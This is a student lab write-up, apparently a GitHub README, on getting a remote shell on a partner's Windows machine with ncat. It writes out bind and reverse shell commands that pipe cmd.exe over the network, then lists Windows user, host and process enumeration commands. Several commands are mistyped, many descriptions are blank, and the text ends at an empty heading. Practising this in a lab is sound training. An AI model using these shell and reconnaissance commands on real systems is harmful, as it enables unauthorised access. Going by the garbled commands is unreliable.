# What is this assignment?
- In this assignment we are tasked on on obtaining a shell on our remote computer 
***

# What were the commands used? Part 1
- We start off this assignment by downloading nmap allowing our systems to ping each other 

- After this my teammate became Eve (attack) and I became Alice (victim). In the picture below I run the command `ncat -l 8001 -e cmd.exe -v` which switches my port to 8001. Then Eve runs the command `nact 10.0.16.138 8001` which allows access to my computer and all my files. During this a prompt is given saying " Microsoft Windows [Version 6.1.7601] Copyright (c) 2018Microsoft Corporation.  All rights reserved. " on Alice's command prompt. Then Alice runs the command `c:\Program Files\Nmap` giving access full access to my computer. Alice then runs `ipconfig\all` which dispalys the IP address of the windows system.

## Eve's POV
![image](https://user-images.githubusercontent.com/113852568/193849512-2bc7dcf8-6cba-44aa-8c21-0ca29eaa9522.png)
![image](https://user-images.githubusercontent.com/113852568/193851167-4a4b7b92-1c9a-4dfe-a312-36308887aeb3.png)

## Alice's POV
![image](https://user-images.githubusercontent.com/113852568/193847675-30e0cc34-471b-477c-9fd7-c7c12e41e96c.png)
***

# What were the commands used? Part 2
- We start this off with Eve running the command `ncat -l 8080 -vv` which allows for Alice to execute the command cmd.exe and push the command prompt over to Eve. Now I have access to Alice's command prompt as seen with the IP address being Alice's
![image](https://user-images.githubusercontent.com/113852568/193852531-af564119-d32f-4423-a391-09cba62014df.png)
![image](https://user-images.githubusercontent.com/113852568/193853256-05a6dd22-825b-44e0-8793-941645207029.png)

### Now we will be running some commands to get some data of Alice

- `net users`: This allows us to get the list of all local users
![image](https://user-images.githubusercontent.com/113852568/193854325-1144d1e5-2513-4e9d-9cd0-51ccc646cfcf.png)

- `net view`: Enumerates the other hosts 

- `net user/DOMAIN`: Enumerates users on this domain

- `tasklist /svc`: 

- `arp -a`: 

- `tasklist/s IP_ADDRESS`:

- `vmic product get name, version, installlocation`:

- `wmic process`: 

- `wmic os`:
![image](https://user-images.githubusercontent.com/113852568/193855909-9268accd-9749-41c2-8bdf-88a86f31586b.png)

- `wmic useraccount`:
![image](https://user-images.githubusercontent.com/113852568/193856250-2fe46958-b99a-44f5-bc18-023eea80cd6e.png)

- `systeminfo`: shows detailed host information
![image](https://user-images.githubusercontent.com/113852568/193855655-cc4ecd1a-8035-4fde-950b-22d50de80d15.png)


***


# What went wrong?
